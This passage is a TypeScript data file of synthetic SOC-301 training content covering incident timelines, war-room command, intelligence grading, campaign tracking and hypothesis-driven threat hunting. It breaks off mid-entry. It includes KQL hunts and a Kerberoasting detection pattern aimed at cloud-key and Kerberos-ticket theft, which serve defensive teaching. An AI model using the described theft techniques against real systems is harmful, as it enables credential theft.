// ============================================================
// CyberRange SOC — Academy 5.0 lesson enrichment · SOC-301 (L3)
// Senior Analyst / Threat Hunter: methodology, campaign
// analysis, hunting craft, data science, advanced endpoint/
// identity/network/cloud hunting, detection engineering,
// purple teaming, SOC architecture, AI assistance.
// All samples are SYNTHETIC TRAINING DATA written for this
// lesson. Public addresses use RFC 5737 documentation ranges;
// internal addresses use RFC 1918 space.
// ============================================================

import type { TrackEnrichment } from './academy-enrich'

export const L3_ENRICH: TrackEnrichment = {

  'l3-11': {
    intro: 'L3 analysis means cases with contradictory evidence: clocks that disagree, artifacts that were cleaned, telemetry that conflicts, and a timeline that must still support decisions. The senior-analyst skill is forensic reasoning under uncertainty — sequencing conflicting sources, quantifying confidence per claim, and knowing when "inconclusive" is the professional answer. The on-shift problem: build the master timeline of a major incident where the sources fight each other, and defend every assertion to an executive and an auditor in the same afternoon.',
    prereqs: ['l2-12', 'l2-16'],
    baseline: [
      { context: 'Source disagreement', normal: 'Sources disagree on timing by seconds-to-minutes (clock drift, batching); the disagreement itself is quantified and resolved against a reference', suspicious: 'Analysts silently preferring whichever source supports the narrative; or averaging conflicting timescamps and inventing a third, fictional time', note: 'Disagreement is data: quantify each source\'s skew against a common reference event, then weight — never average away a conflict you did not explain' },
      { context: 'Confidence in composite timelines', normal: 'Each timeline entry carries its source and confidence; entries derived from reconstruction are visually distinct from raw observations', suspicious: 'A single flat timeline where inferences and observations look identical — the reader cannot tell fact from model', note: 'Two-tier timelines (observed vs reconstructed) survive audit; flat ones get shredded in review' },
      { context: 'The inconclusive verdict', normal: 'Some questions close as "insufficient evidence to determine" with the specific missing evidence named', suspicious: 'Forcing a binary answer under stakeholder pressure — the weakest moment of most major-incident reports', note: 'Naming the missing evidence converts inconclusive from failure into a bounded statement with a path to resolution' },
    ],
    evidence: [
      {
        label: 'The source-disagreement resolution', source: 'Major-incident analysis (synthetic training data)',
        kind: 'other',
        content: `PROBLEM: three sources give three times for "first C2
connection" on the compromised host.

  EDR event:        09:14:36
  Zeek conn record: 09:14:41
  Proxy log:        09:14:52   (5s late vs Zeek, 16s vs EDR)

RESOLUTION PROCEDURE:
 1. Reference event visible in ALL sources (the host's earlier
    HTTPS to the sanctioned sync service, timestamped by NTP-
    synced infra): EDR 08:02:11 / Zeek 08:02:14 / proxy
    08:02:26.
 2. Derived skew: EDR ~0s (host NTP-healthy), Zeek +3s
    (sensor processing delay, consistent), proxy +15s
    (batching interval, consistent with its 15s flush cycle).
 3. Skew-corrected C2 times: all three agree at ~09:14:36-37.
 4. Timeline entry written with BOTH raw and corrected values:
    "C2 connection established 09:14:36Z (EDR, corrected;
    raw: EDR 09:14:36, Zeek 09:14:41, proxy 09:14:52 — skew
    analysis attached, confidence HIGH)."

THE ANTI-PATTERN (explicitly rejected): "the first C2 was at
09:14:43, the average of the three sources" — an invented
time matching no system's clock, defended by nobody's telemetry.`,
        fields: [
          { name: 'the reference-event method', meaning: 'an event visible in every source anchors the skew calculation per source' },
          { name: 'skew-corrected entry format', meaning: 'raw values preserved AND correction shown: the audit-grade timeline format' },
          { name: 'the rejected average', meaning: 'averaging unexplained conflict fabricates evidence — the failure mode named to be avoided' },
        ],
        proves: 'A repeatable procedure for converting source disagreement into quantified, documented confidence',
        doesNotProve: 'That corrected times are perfect — they are bounded claims with stated tolerance, which is the point',
        correlateWith: ['NTP sync states of each source', 'the reference event in all sources', 'the attached skew analysis'],
      },
      {
        label: 'The two-tier master timeline', source: 'Major-incident documentation (synthetic training data)',
        kind: 'other',
        content: `MASTER TIMELINE — INC-2299 (synthetic, excerpt)
LEGEND: [O] = observed (raw telemetry)   [R] = reconstructed
        (inference from evidence; method cited)

[R] Feb 26 ~04:00±6h  credential phishing email sent to
      target (reconstructed from mail-header Received chain +
      similar-campaign timing; header times untrustworthy —
      sending client clock unknown. Method: header analysis)
[O] Feb 28 09:02:11  mail delivered to 4 mailboxes (gateway)
[O] Feb 28 09:11:42  credential page visited (proxy, skew-
      corrected per analysis A-1)
[O] Feb 28 09:12:29  suspicious sign-in success (IdP)
[R] Feb 28 09:12-09:44  mailbox access by attacker session
      (OBSERVED: session events exist; RECONSTRUCTED: which
      specific items were opened — audit sampling shows reads
      but not per-item granularity; confidence MEDIUM)
[O] Feb 28 09:44:02  exfil-forwarding rule created (audit)
[O] Feb 28 22:41:03  ransomware precursors on finance cluster
      (EDR; host clock verified via reference event A-2)
[R] Feb 28 22:05-22:58  ~400MB staged & uploaded (SRUM + flow
      + cloud audit agree within 5%; see exfil analysis A-4;
      confidence HIGH)
[R] ???  lateral movement to srv-fin-db-03 — NOT
      ESTABLISHED: missing-evidence analysis A-7 shows the
      relevant DC events fall inside the 506-record deletion
      gap; the prefetch evidence supports "happened before
      22:41" but not the path. OPEN ITEM with named evidence
      that would resolve it (DC backup restore).`,
        fields: [
          { name: '[O]/[R] legend enforcement', meaning: 'observed and reconstructed entries are visually and semantically distinct — the reader always knows the evidence class' },
          { name: 'confidence + method citations', meaning: 'every [R] cites how it was built; every [O] cites its source' },
          { name: 'the OPEN ITEM format', meaning: 'inconclusive with the specific resolving evidence named — bounded uncertainty instead of forced closure' },
        ],
        proves: 'The master timeline as a defensible instrument: fact/reconstruction separation, method citations, honest open items',
        doesNotProve: 'That the open items will ever close — some never do; the format guarantees the LIMITS are as rigorous as the claims',
        correlateWith: ['the skew analyses (A-1, A-2)', 'the exfil analysis (A-4)', 'the missing-evidence analysis (A-7)'],
      },
    ],
    interview: [
      'Three sources disagree on a key timestamp by up to 16 seconds. Walk me through your resolution procedure — and the trap you avoid.',
      'Why are observed and reconstructed timeline entries kept visually distinct, even when the reconstruction is high-confidence?',
      'When is "insufficient evidence to determine" the right verdict, and how do you write it so it helps rather than frustrates?',
    ],
    refs: [
      { label: 'NIST SP 800-86 — forensic analysis methodology (evidence handling and analysis discipline)', note: 'the base methodology, extended here with source-weighting practice' },
      { label: 'RFC 5424 — syslog timestamp semantics (and NTP per RFC 5905) for clock-discipline ground truth', note: 'why clocks disagree and how to reason about their disagreement' },
    ],
    summary: {
      keyPoints: [
        'Source disagreement is quantified against a reference event, never averaged away.',
        'Two-tier timelines: observed vs reconstructed, each with source, method and confidence.',
        'Inconclusive verdicts name the missing evidence — bounded uncertainty is a deliverable.',
        'Composite confidence derives from converging independent sources with stated tolerance.',
      ],
      next: 'Next: major incident command — running the response itself, not just the analysis.',
    },
  },

  'l3-08': {
    intro: 'On a major incident, someone coordinates: roles, cadence, decision log, escalation paths, and the interface between technical truth and executive action. L3 analysts often wear the technical-lead hat inside that command structure — owning the analysis function, feeding the commander, and keeping the specialist work parallelized without collisions. The problem this lesson solves: run the technical wing of a major incident so that every analyst knows their lane, every decision is logged, and the war room produces decisions rather than noise.',
    prereqs: ['l2-11', 'l3-11'],
    baseline: [
      { context: 'Role clarity during majors', normal: 'Commander, technical lead, comms lead, scribe, liaison roles named and visible; workstreams have owners', suspicious: 'Everyone analyzing everything (duplicated effort, contradictions); no scribe (decisions evaporate); commander also deep-in-the-weeds analyzing', note: 'The two classic command failures: the commander who cannot let go of the keyboard, and the room of specialists with no coordination' },
      { context: 'Decision log discipline', normal: 'Every significant action logged: time, decision, owner, rationale, reversibility', suspicious: 'Decisions made verbally in the hall; rationale reconstructed afterward; reversible decisions treated as irreversible (over-caution) or vice versa', note: 'The log is the major-incident product that survives: post-incident review, legal and audit all read it' },
      { context: 'Analysis-vs-response tension', normal: 'Technical lead sequences evidence-sensitive actions before destructive ones, with documented tradeoffs', suspicious: 'Analysis-blocking-response deadlocks, or response destroying evidence wholesale without acknowledgment', note: 'The technical lead exists largely to manage THIS tension: quantify what a destructive action costs the investigation, let the commander decide with that number' },
    ],
    evidence: [
      {
        label: 'The war-room board, first 30 minutes', source: 'Major-incident command artifacts (synthetic training data)',
        kind: 'other',
        content: `MAJOR INCIDENT MI-2026-07 — war-room board (T+00:00-00:30)

ROLES (named, visible on the board):
  Commander: SOC manager (decisions, resources, exec interface)
  Technical lead: L3 analyst (this author — analysis function,
    evidence sequencing, workstream synthesis)
  Comms lead: runs stakeholder cadence
  Scribe: decision log + timeline capture (dedicated person)
  Liaisons: infra, legal, HR (called, not standing)

WORKSTREAMS (each: owner, question, next update):
  WS-1 containment: infra on-call — "can we isolate the finance
    VLAN without killing payroll batch?" — update :10
  WS-2 scoping: L2 pair — "which hosts show the precursor
    pattern?" — update :15
  WS-3 forensics: L3 + DFIR — "memory+disk on 2 representative
    hosts before reimage" — update :20
  WS-4 data-impact: L2 — "egress accounting, 72h window" — :25

DECISION LOG (excerpt):
  22:47 D-01 isolate finance VLAN (Commander; rationale:
    worm-rate spread; reversibility: HIGH — switch-level,
    restorable in minutes; cost-to-investigation: minimal)
  22:53 D-02 DELAY reimage of 2 hosts until WS-3 captures
    (Technical lead escalated; Commander approved; cost:
    40 min of continued risk on already-isolated hosts —
    accepted, logged)
  23:02 D-03 exec brief at 23:30, then every 2h (Comms)`,
        fields: [
          { name: 'ROLES with functions', meaning: 'named people, defined functions — including the dedicated scribe most rooms skip' },
          { name: 'WS-entries with next-update times', meaning: 'parallelism with synchronization points: the anti-collision mechanism' },
          { name: 'decision-log entries D-01/D-02', meaning: 'time + decision + owner + rationale + reversibility + investigation-cost: the full decision record' },
          { name: 'D-02 in particular', meaning: 'the technical lead\'s core contribution: quantifying evidence cost so the commander trades with real numbers' },
        ],
        proves: 'The command skeleton: roles, workstreams, decision log — the machinery that turns specialists into a response',
        doesNotProve: 'That structure guarantees good decisions — it guarantees REVIEWABLE decisions, which is what scale demands',
        correlateWith: ['the executive brief cadence', 'the post-incident review that reads this log', 'the evidence-capture workstream'],
      },
      {
        label: 'The technical-lead synthesis rhythm', source: 'Command log (synthetic training data)',
        kind: 'other',
        content: `TECHNICAL LEAD — SYNTHESIS RHYTHM (the 30-min loop):

:00  COLLECT: each WS owner gives 3 lines max:
      finding / confidence / what would raise it
:05  INTEGRATE: update the master timeline (two-tier);
      mark contradictions between WS findings — resolve or
      flag (never ignore)
:10  PRIORITIZE: next-30-min questions ranked by decision
      impact: "does WS-4's egress number change the
      notification decision?" beats "what registry key X".
:15  ISSUE: WS owners get their next question + any revised
      constraints ("stop: that host is now evidence-only")
:20  COMMANDER UPDATE: the 5-line brief:
      what we know (top 3, with confidence) / what changed /
      what we don't know (top 1) / decisions needed / next
:25  scribe check: decision log complete, timeline synced
:30  repeat

THE RULE THE RHYTHM ENFORCES: the technical lead does not
DO the analysis — owns its coherence. The moment the lead is
the only one who can integrate the findings, the room has a
single point of failure and the incident owns you.`,
        fields: [
          { name: 'the 3-line WS format', meaning: 'finding/confidence/what-would-raise-it: compact, honest, decision-oriented' },
          { name: 'the prioritize-by-decision-impact step', meaning: 'analysis serves decisions: the ranking criterion that keeps the room effective' },
          { name: 'the closing rule', meaning: 'the lead as integrator, not sole analyst: the scalability (and survivability) principle' },
        ],
        proves: 'The cadence that keeps a major incident coherent without burning the lead',
        doesNotProve: 'That every incident fits the loop — majors diverge; the loop is the restore point you return to, not a cage',
        correlateWith: ['the war-room board', 'the decision log', 'the two-tier master timeline'],
      },
    ],
    interview: [
      'Name the major-incident roles and the one most rooms forget to staff.',
      'What does the technical lead escalate to the commander, and in what format?',
      'How do you sequence evidence-sensitive actions against containment urgency — give the tradeoff in numbers.',
    ],
    refs: [
      { label: 'NIST SP 800-61 — incident handling team structure and communication guidance', note: 'the structural baseline this operationalizes' },
      { label: 'FEMA/NIMS ICS fundamentals (incident command system, public training materials)', note: 'the command doctrine the security industry borrowed — worth reading at the source' },
    ],
    summary: {
      keyPoints: [
        'Command skeleton: named roles (with a dedicated scribe), workstreams with owners and update times, a decision log with rationale and reversibility.',
        'The technical lead owns analysis coherence, not all the analysis; the 30-min rhythm collects, integrates, prioritizes, issues.',
        'Evidence-vs-response tension is quantified and decided by the commander with the cost visible.',
        'Structure exists to make decisions reviewable — the property scale demands.',
      ],
      next: 'Next: intelligence-led analysis — evaluating reporting quality and turning outside intelligence into hunt hypotheses.',
    },
  },

  'l3-12': {
    intro: 'L3 consumes intelligence critically: vendor reports range from excellent to marketing, and the senior skill is evaluating the reporting itself — source reliability, evidence chains, analytic-tradecraft quality — before betting hunt time on its conclusions. The problem this lesson solves: grade incoming intelligence with a structured rubric, extract testable hypotheses from it, and feed the hunt program with the reports that deserve it while politely retiring the rest.',
    prereqs: ['l2-05', 'l2-23'],
    baseline: [
      { context: 'Report quality distribution', normal: 'A mix: a few deep technical reports with reproducible detail, more mid-tier summaries, some pure marketing', suspicious: 'Reports with IOCs but no TTP depth; claims of attribution without stated basis; "novel attack" framing on documented techniques', note: 'The rubric grades evidence transparency and testability — not vendor brand or writing quality' },
      { context: 'Hypothesis extraction', normal: 'Each accepted report yields explicit hunt hypotheses: observable + telemetry + expected result if true', suspicious: 'Reports converted to block-lists only (the IOCs) with the TTP narrative discarded — the most common intelligence waste', note: 'The TTPs are the durable layer (the pyramid lesson): every report\'s techniques should generate at least one hunt hypothesis' },
      { context: 'Disconfirming intelligence', normal: 'Hunt results feed back to the intelligence assessment: confirmed/refuted/unobserved, each with evidence', suspicious: 'One-way consumption: reports consumed, hunts run, results never compared back to the original claims', note: 'The loop is what makes intelligence-led hunting scientific: the report predicted observables; your estate answers' },
    ],
    evidence: [
      {
        label: 'The report-grade rubric, applied', source: 'Intelligence evaluation worklog (synthetic training data)',
        kind: 'other',
        content: `REPORT UNDER REVIEW: "Threat Group X uses cloud
key-theft" (vendor, dated last week) — SYNTHETIC EXAMPLE

RUBRIC (scored 0-2 each):
 E1 Evidence transparency: are raw artifacts (logs, PCAP,
    configs) shown, or only conclusions?
    Score: 1 — screenshots of logs, no raw artifacts, but
    specific enough to verify (event IDs, fields named)
 E2 Testability: could we observe these TTPs in OUR telemetry?
    Score: 2 — the described chain (phish -> consent grant ->
    key access -> storage key rotation) maps to audit events
    we collect
 E3 Analytic tradecraft: are claims separated by confidence,
    alternative explanations addressed?
    Score: 1 — attribution claim ("Group X") presented without
    basis; TTP claims well-separated though
 E4 Novelty vs documentation: are the "new" techniques actually
    documented elsewhere?
    Score: 1 — the key-theft chain is a competent assembly of
    known techniques; framing oversells novelty
 E5 Corroboration: independent reporting agreeing?
    Score: 0 — single source at review time

TOTAL: 5/10 — ACCEPT for hypothesis generation; the TTP chain
is actionable regardless of the attribution weakness.
REJECT for: attribution-dependent decisions (E3=1, E5=0).

EXTRACTED HYPOTHESES (the product):
 H1: consent grants followed by storage-key access in our
    cloud audit = the described chain (testable, 30-day
    retro + forward watch)
 H2: anomalous key-rotation events without change tickets
    (secondary observable)
 BOTH logged to the hunt backlog with the report cited.`,
        fields: [
          { name: 'E1-E5 rubric', meaning: 'evidence transparency, testability, tradecraft, novelty honesty, corroboration — the axes that predict usefulness' },
          { name: 'ACCEPT for / REJECT for', meaning: 'split verdicts: a report can be gold for TTPs and useless for attribution — grade per use' },
          { name: 'H1/H2 format', meaning: 'hypotheses with observable + telemetry + window: ready for the hunt queue, source-cited' },
        ],
        proves: 'Intelligence evaluation as a structured, auditable gate between reporting and hunt investment',
        doesNotProve: 'That rubric scores are objective — they are structured judgment; the value is consistency and comparability across reports',
        correlateWith: ['the hunt backlog', 'corroborating sources as they appear', 'estate telemetry inventory (E2 check)'],
      },
      {
        label: 'The feedback loop — hypotheses answered', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `HYPOTHESIS H1 RETRO-HUNT (30 days, cloud audit):

QUERY (KQL):
  AuditLogs
  | where TimeGenerated > ago(30d)
  | where OperationName == "Consent grant" or
        OperationName == "Add service principal"
  | join kind=inner (
      AuditLogs
      | where OperationName in
          ("Update storage key", "Regenerate key")
      | by UserId
    ) on UserId
  | where (key_time - consent_time) between (0m .. 24h)

RESULT: 2 user-accounts show consent-then-key-regeneration
within the window. Enrichment:
  acct-1: dev-team service account; consent + key rotation
    match a documented deploy pipeline (change ticket found;
    BENIGN — pipeline pattern)
  acct-2: SAME PATTERN, no change ticket, consent granted to
    an app with no publisher, from an ASN with no prior
    history for the account -> ESCALATED as case; confirmed
    unwanted third-party app (misuse, not the vendor's Group
    X — attribution did NOT transfer; the TTP pattern did)

INTELLIGENCE FEEDBACK (written back to the assessment):
 H1: OBSERVED in estate (1 unwanted instance; benign variant
    documented). Report's TTP chain: USEFUL (would have caught
    the case as a forward detection). Attribution: still
    unsupported by anything we observed.
 RUBRIC REVISIT: E5 (corroboration) rose to 1 after a second
 vendor published similar TTPs — quality tracking is living.`,
        fields: [
          { name: 'the hypothesis-shaped query', meaning: 'testability made literal: the report\'s claim became a query with a time window' },
          { name: 'benign variant documented', meaning: 'the false-positive path recorded: pipeline deployments legitimately walk this chain — detection must account for them' },
          { name: 'INTELLIGENCE FEEDBACK block', meaning: 'the loop closed: the report graded again with estate evidence, its claims answered not just consumed' },
        ],
        proves: 'The full intelligence-led cycle: report → rubric → hypotheses → retro-hunt → findings → revised assessment',
        doesNotProve: 'That every hypothesis resolves this cleanly — many close unobserved; those also feed back (absence as evidence, bounded by coverage)',
        correlateWith: ['the hunt backlog and its results log', 'detection engineering (the forward rule this generates)', 'the original report (for the feedback channel)'],
      },
    ],
    interview: [
      'Grade a report for me: the rubric axes and what a split verdict (accept for TTPs, reject for attribution) looks like.',
      'How do you convert a report\'s narrative into a testable hypothesis? Give the format.',
      'Why does the feedback loop (report claims vs estate observations) matter more than the initial consumption?',
    ],
    refs: [
      { label: 'Richards Heuer — Psychology of Intelligence Analysis (CIA CSI), esp. Chapter 4 (strategies for analytical judgment)', note: 'the tradecraft standard the rubric operationalizes' },
      { label: 'ICD 203 — Analytic Standards (US Intelligence Community, public)', note: 'the professional bar for separated claims and stated confidence' },
    ],
    summary: {
      keyPoints: [
        'Grade intelligence on evidence transparency, testability, tradecraft, novelty honesty, corroboration — per intended use.',
        'Reports yield hypotheses (observable + telemetry + window), not just IOC lists; the TTP narrative is the durable part.',
        'Retro-hunts test reports against your estate; benign variants found become detection requirements.',
        'The feedback loop closes: observations revise the assessment, and rubric scores track over time.',
      ],
      next: 'Next: APTs and campaign tracking — clustering intrusions into named campaigns and reasoning about actors at depth.',
    },
  },

  'l3-05': {
    intro: 'APTs are campaigns, not incidents: multi-month operations with evolving infrastructure, shared tooling and strategic objectives. L3 analysis of them means clustering intrusions into tracked campaigns, reasoning about actor capability and intent from behavior, and maintaining the longitudinal view that individual cases cannot. The problem this lesson solves: build and maintain campaign tracking — cluster incidents by converging evidence, name and version campaigns responsibly, and produce the strategic assessments leadership uses to allocate defense.',
    prereqs: ['l2-14', 'l3-12'],
    baseline: [
      { context: 'Campaign clustering discipline', normal: 'Clusters built on converging corners (infrastructure + capability + victimology); cluster splits documented when evidence diverges', suspicious: 'Campaigns defined by malware family alone (the weakest key); or by "it feels like the same actor" — narrative clustering without evidence convergence', note: 'The Diamond lesson at campaign scale: clusters live and die by their evidence keys, and splits are as informative as merges' },
      { context: 'Naming and tracking hygiene', normal: 'Internal cluster IDs with documented aliases to public names; version notes when the actor re-tools; tracking records dated', suspicious: 'Adopting vendor names wholesale (inheriting their conflations); campaign records that never mention uncertainty; conflating activity clusters with attributed organizations', note: 'Internal IDs keep your clusters honest; public-name mapping is a translation layer, not an identity' },
      { context: 'Longitudinal assessment output', normal: 'Campaign dossiers: timeline, capability evolution, infrastructure generations, victimology, current activity level — updated on trigger', suspicious: 'Point-in-time snapshots never refreshed; strategic claims ("they target our sector") without victimology evidence; activity levels asserted from stale data', note: 'A campaign record without a last-reviewed date is a liability — actors evolve, and stale dossiers misdirect resources confidently' },
    ],
    evidence: [
      {
        label: 'A campaign dossier, maintained', source: 'Campaign tracking system (synthetic training data)',
        kind: 'other',
        content: `CAMPAIGN DOSSIER C-118 "ExampleLoader-finance" [SYNTHETIC]
internal ID: C-118 | public aliases: "Group Echo" (Vendor A),
  "FIN-crew-7" (Vendor B) — mapping recorded, conflation NOT
  endorsed: the vendors' clusters are BROADER than ours
last reviewed: 2026-03-08 | activity level: ACTIVE

TIMELINE (our estate + corroborated public reporting):
  2025-Q3: first finance-themed lures; ExampleLoader v1
  2025-Q4: v2 adds Rundll32 proxy execution (our INC-2262)
  2026-Q1: infrastructure generation 4 (registrar pattern
    from the L2-23 lesson); backup-C2 redundancy added
  2026-03: OAuth-consent variant observed (our H-2026-14
    catch) — capability EXTENSION, not replacement

CAPABILITY EVOLUTION (the trend that matters):
  v1 credential-only -> v2 code-execution -> 2026 identity-
  persistence layer: the campaign is moving from intrusion
  toward DURABLE ACCESS. Defensive implication filed: the
  identity-consent detections outrank loader signatures in
  backlog priority.

VICTIMOLOGY (ours + ISAC-shared):
  finance functions at mid-size orgs, 6 confirmed across
  the sharing community; sector-wide pattern, not org-
  specific targeting of us — assessed MODERATE confidence.

INFRASTRUCTURE GENERATIONS: 4 tracked; rotation cadence
  ~weekly; pattern keys (registrar/proxy/naming) stable
  across generations — the detections hunt the pattern.

OPEN QUESTIONS: initial-access broker relationship (does
  C-118 buy access?); one unexplained toolset gap between
  our two intrusions. Both questions owned, dated.`,
        fields: [
          { name: 'internal ID + alias mapping', meaning: 'our cluster, our evidence keys; public names as translation — the conflation warning explicit' },
          { name: 'capability evolution trend', meaning: 'the strategic product: where the actor is GOING, with the defensive implication filed, not implied' },
          { name: 'open questions with owners', meaning: 'a living dossier names what it does not know — completeness theater is forbidden' },
        ],
        proves: 'Campaign tracking as a maintained intelligence product: timeline, evolution, victimology, generations, open questions',
        doesNotProve: 'Attribution to an organization — the dossier deliberately stops at the activity cluster; org-level claims need evidence classes we do not hold',
        correlateWith: ['the incident records feeding the cluster', 'ISAC-shared victimology (TLP-scoped)', 'the detection backlog implications'],
      },
      {
        label: 'The cluster split — when evidence diverges', source: 'Campaign tracking records (synthetic training data)',
        kind: 'other',
        content: `CLUSTER SPLIT RECORD — C-104 → C-104 + C-121 [SYNTHETIC]

BACKGROUND: C-104 ("ExampleCrypt ransomware cluster") had
  9 intrusions including our INC-2299, unified by encryptor
  traits + leak-site style.

DIVERGENCE EVIDENCE (accumulated over a quarter):
 1. loader ancestry: 7 of 9 used the ExampleLoader chain;
    2 (incl. ours) used a DIFFERENT stager — deployment
    tooling divergence noted but initially credited to
    re-tooling
 2. infrastructure: the 2 divergent intrusions staged via a
    hosting neighborhood DISJOINT from the 7 (no shared
    registrars, no naming-pattern overlap)
 3. victimology timing: the 2 hit during a known pause in
    the 7's activity — parallel operators, not a wave
 4. config campaign-ids (the L2-06 lesson's extraction):
    DIFFERENT id namespaces — the strongest single signal

SPLIT DECISION (recorded with the evidence):
  C-104 retains 7 intrusions (ransomware-as-a-service
  operator hypothesis); C-121 formed for the 2 (affiliate
  or separate operator re-using public tooling — the more
  parsimonious explanation for shared encryptor traits
  given everything ELSE diverges).

CONSEQUENCES OF THE SPLIT:
  - retro-hunt IOCs re-scoped per cluster (a C-121 IP was
    being watched under C-104 assumptions — fixed)
  - the "actor pause" narrative corrected (no pause; two
    actors)
  - public-report mapping updated: Vendor A's "Group Zeta"
    maps to C-104 only; their broader claims noted as
    their clustering choice

THE TRACKING LESSON: splits are not failures of the
  original clustering — they are the system working. The
  evidence that splits clusters is the same evidence that
  makes clusters actionable.`,
        fields: [
          { name: 'the four divergence signals', meaning: 'tooling, infrastructure, timing, config namespaces — convergence in reverse, each independently checked' },
          { name: 'the parsimonious explanation note', meaning: 'shared PUBLIC tooling ≠ shared operator: the RaaS economy makes tool-sharing the null hypothesis' },
          { name: 'the consequences list', meaning: 'splits have operational cost when delayed: miscoped IOCs and wrong narratives — the reason to split early' },
        ],
        proves: 'Cluster maintenance including the hard part: splitting on divergent evidence, with operational consequences handled',
        doesNotProve: 'That C-104/C-121 are the final shape — future evidence may merge or split again; the records support re-analysis',
        correlateWith: ['the original 9 intrusion records', 'the config-extraction campaign-ids', 'vendor-report mapping table'],
      },
    ],
    interview: [
      'Why are malware-family-only campaigns weak? What evidence keys build strong clusters?',
      'When do you split a campaign? Give the divergence signals and one operational cost of splitting late.',
      'What belongs in a campaign dossier that an incident report cannot carry?',
    ],
    refs: [
      { label: 'Caltagirone, Pendergast, Betz — Diamond Model (activity groups and clustering axioms)', note: 'the clustering discipline, from the source' },
      { label: 'MITRE ATT&CK Groups knowledge base (naming and conflation caution notes)', note: 'how the public taxonomies themselves warn against over-conflation' },
    ],
    summary: {
      keyPoints: [
        'Campaigns cluster on converging evidence keys (infrastructure, capability, victimology, config namespaces) — family-only clusters are hypotheses.',
        'Internal IDs with public-alias mapping keep tracking honest; splits are the system working, done early.',
        'Dossiers carry the longitudinal products: capability evolution, infrastructure generations, victimology, open questions — all dated.',
        'Strategic implications (detection priorities) get filed explicitly, not left for readers to infer.',
      ],
      next: 'Next: threat hunting methodology — the disciplined, hypothesis-driven search for what detections missed.',
    },
  },

  'l3-01': {
    intro: 'Threat hunting is the disciplined search for what detections missed: hypothesis-driven, telemetry-informed, and honest about coverage. The L3 hunter frames hypotheses from intelligence and anomaly, designs queries that would reveal the hypothesized behavior, and — critically — knows when a hunt found nothing because nothing was there versus because nothing was visible. The problem this lesson solves: run hunts as experiments with documented hypotheses, methods, results and coverage claims, feeding detections and intelligence on every cycle.',
    prereqs: ['l2-04', 'l3-12'],
    baseline: [
      { context: 'Hunt framing', normal: 'Hunts open with a written hypothesis: the behavior, the telemetry that would show it, the expected shape of results', suspicious: 'Fishing expeditions ("looking for weird stuff") that generate unverifiable claims and burn days; or copy-pasted community hunts run blind to local telemetry', note: 'The hypothesis is what makes a hunt scientific: it can fail cleanly, and a clean failure is a coverage statement' },
      { context: 'Hunt results', normal: 'Every result triaged to benign-explained / suspicious-case / hunt-lead; benign findings documented as baselines', suspicious: 'Unvetted result lists exported straight to stakeholders; or the classic "0 results = safe" without coverage analysis', note: 'Zero-result hunts must state what telemetry the query actually touched — absence of evidence claims are bounded by what the sensors saw' },
      { context: 'Hunt output pipeline', normal: 'Each hunt yields: detections for confirmed-malicious shapes, baselines for benign shapes, coverage notes for blind spots', suspicious: 'Hunt findings closing as tickets with none of the three products — the same hunt re-runs manually next quarter', note: 'A hunt that produces no durable artifact (rule, baseline, or documented gap) was entertainment' },
    ],
    evidence: [
      {
        label: 'A hunt run as an experiment', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `HUNT H-2026-14 — "OAuth tokens as persistence"
HYPOTHESIS (from CTI-graded report + our BEC history):
  attackers maintain mailbox access via OAuth grants whose
  consent events cluster right after suspicious sign-ins.
  Observable: consent-grant audit events within 24h after
  sign-ins from new ASNs for the same user.

TELEMETRY CHECK (before querying — the coverage step):
  IdP sign-in logs: collected, 180d retained. ✓
  Consent/app audit: collected, 90d retained. ✓ (window
  bounded to 90d — stated in the claim)
  MDM device-enrollment events: NOT collected -> device-
  context enrichment unavailable (gap noted)

QUERY (the hypothesis, executable):
  SigninLogs | where TimeGenerated > ago(90d)
    | where isnotempty(ASN) and
        ASN !in (prior_30d_asns_per_user())
    | join (AuditLogs
        | where OperationName == "Consent grant") on UserId
    | where consent_time - signin_time between (0..24h)

RESULTS: 7 accounts with the pattern.
  4 = documented SaaS onboarding (change tickets) -> BENIGN
      BASELINE recorded (onboarding shape: IT-initiated,
      vendor-verified apps)
  2 = marketing-tool trials by users (policy finding, not
      security case) -> policy-feedback artifact
  1 = consent to unknown-publisher app after impossible-
      travel sign-in -> CASE opened (confirmed unwanted
      persistence; joins the campaign cluster)

PRODUCTS (the three durable outputs):
  1. DETECTION: consent-after-new-ASN within 24h, excluding
     the onboarding baseline shape -> DET-104
  2. BASELINE: legit onboarding pattern documented
  3. COVERAGE NOTE: MDM enrichment gap filed (GAP-31)`,
        fields: [
          { name: 'HYPOTHESIS with provenance', meaning: 'the behavior + observable + expected shape — with where the idea came from (graded intel + own history)' },
          { name: 'TELEMETRY CHECK first', meaning: 'the step most hunts skip: what CAN this query see, with the claim window bounded by retention' },
          { name: 'RESULTS triaged three ways', meaning: 'benign/baseline, policy/finding, case — every result has a disposition and a product' },
          { name: 'PRODUCTS list', meaning: 'detection + baseline + coverage note: the durable outputs that outlive the hunt' },
        ],
        proves: 'The hunt as a documented experiment: hypothesis, coverage, method, triaged results, durable products',
        doesNotProve: 'That the estate is clean of OAuth persistence — the claim is bounded to the 90d window and the audited telemetry, as stated',
        correlateWith: ['DET-104 (the detection output)', 'GAP-31 (the coverage gap)', 'the campaign cluster the case joined'],
      },
      {
        label: 'The zero-result hunt — writing absence honestly', source: 'Hunt program records (synthetic training data)',
        kind: 'other',
        content: `HUNT H-2026-16 — "Kerberoasting from non-standard hosts"
RESULT: ZERO matches.

THE ZERO-RESULT CLAIM (written to the registry):

  "No Kerberoasting-shaped activity (4769 bursts: >5 distinct
  SPNs, single source host, <10 min window) observed across
  all domain controllers, for the queried period (last 90
  days).

  BOUND ON THIS CLAIM:
   a) Telemetry: 4769 events forwarded from all 3 DCs —
      forwarder health verified continuous for the window
      (no gaps > 4 min).
   b) Detection surface: the burst-shape query detects the
      PUBLIC tooling defaults (documented rates); slower/
      quieter tooling (e.g. 1 SPN/hour) is BELOW this
      hunt's sensitivity — not covered by this result.
   c) Alternative channels: any technique extracting tickets
      outside 4769 visibility (e.g. via captured network
      traffic on segment 10.30.x — where we have NO DC
      packet visibility) is unaddressed.

  VERDICT: no evidence of the hypothesized behavior within
  the stated sensitivity and coverage. NOT a claim of
  safety — a claim of absence within bounds."

WHY THIS FORMAT MATTERS: the next hunt planner reads (b) and
knows to design a slow-rate variant; the auditor reads (a)
and trusts the window; the stakeholder reads the verdict and
cannot over-claim. Unbounded zeros are how "we hunted and
found nothing" becomes folklore.`,
        fields: [
          { name: 'the bound-on-claim section', meaning: 'telemetry continuity, detection sensitivity, alternative channels — the three axes that bound any absence claim' },
